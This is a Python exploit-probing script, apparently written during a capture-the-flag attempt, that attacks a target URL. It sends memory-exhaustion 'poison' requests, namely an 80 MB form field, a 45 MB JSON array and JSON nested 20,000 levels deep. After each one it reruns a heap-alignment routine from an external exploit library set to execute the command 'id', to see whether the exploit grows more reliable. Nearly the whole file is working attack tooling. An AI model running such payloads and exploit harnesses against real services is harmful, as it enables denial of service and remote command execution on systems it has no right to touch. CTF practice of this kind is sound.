#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import re
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
PREV = ROOT.parent / "attempt-codex-01"
URL = (ROOT / "target_url.txt").read_text().strip()
OUT = ROOT / "oom_zone_poison_probe.out"
PY312 = Path("/Users/jeromequeck/CTF/.venv/bin/python")


def post_fields(fields: dict[str, str], timeout: int = 12) -> tuple[str, str]:
    data = urllib.parse.urlencode(fields).encode()
    req = urllib.request.Request(URL, data=data, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return str(r.status), r.read(600).decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return str(exc.code), exc.read(600).decode("utf-8", "replace")
    except Exception as exc:
        return exc.__class__.__name__, str(exc)


def basic_alive() -> dict:
    status, body = post_fields({"submit": "{}", "key": "x", "file": "data:,abc"})
    return {"status": status, "body": body[:160].replace("\n", "\\n")}


def poison(kind: str) -> dict:
    if kind == "huge_key":
        fields = {"submit": "{}", "key": "K" * (80 * 1024 * 1024), "file": "data:,x"}
    elif kind == "huge_submit":
        fields = {"submit": "[" + ("0," * (45 * 1024 * 1024)) + "0]", "key": "x", "file": "data:,x"}
    elif kind == "deep_submit":
        fields = {"submit": "[" * 20000 + "0" + "]" * 20000, "key": "x", "file": "data:,x"}
    else:
        raise ValueError(kind)
    status, body = post_fields(fields, timeout=35)
    return {"kind": kind, "status": status, "body": body[:240].replace("\n", "\\n")}


def alignment_once(align: int) -> dict:
    code = f"""
import sys
sys.path.insert(0, {str(PREV)!r})
import blind_r3ctf_lib as b
e = b.Exploit(url={URL!r}, command="id")
try:
    ok = e._try_big_chunks_alignment({align})
    print({{"align": {align}, "ok": ok}})
except Exception as exc:
    print({{"align": {align}, "error": exc.__class__.__name__, "message": str(exc)[:160]}})
"""
    env = os.environ.copy()
    env["PYTHONPATH"] = str(PREV / "vendor")
    p = subprocess.run(
        [str(PY312), "-c", code],
        cwd=ROOT,
        env=env,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        timeout=45,
    )
    return {"align": align, "returncode": p.returncode, "output": p.stdout[-1200:]}


def main() -> None:
    lines: list[str] = []
    lines.append(json.dumps({"url": URL, "initial_alive": basic_alive()}, sort_keys=True))
    for align in [96, 100, 104, 108]:
        lines.append(json.dumps({"phase": "baseline", **alignment_once(align)}, sort_keys=True))
    for kind in ["deep_submit", "huge_submit", "huge_key"]:
        lines.append(json.dumps({"phase": "poison", **poison(kind)}, sort_keys=True))
        lines.append(json.dumps({"phase": "after_poison_alive", **basic_alive()}, sort_keys=True))
        for align in [96, 100, 104, 108]:
            lines.append(json.dumps({"phase": "after_poison_align", "poison_kind": kind, **alignment_once(align)}, sort_keys=True))
    OUT.write_text("\n".join(lines) + "\n")
    print(OUT)


if __name__ == "__main__":
    main()
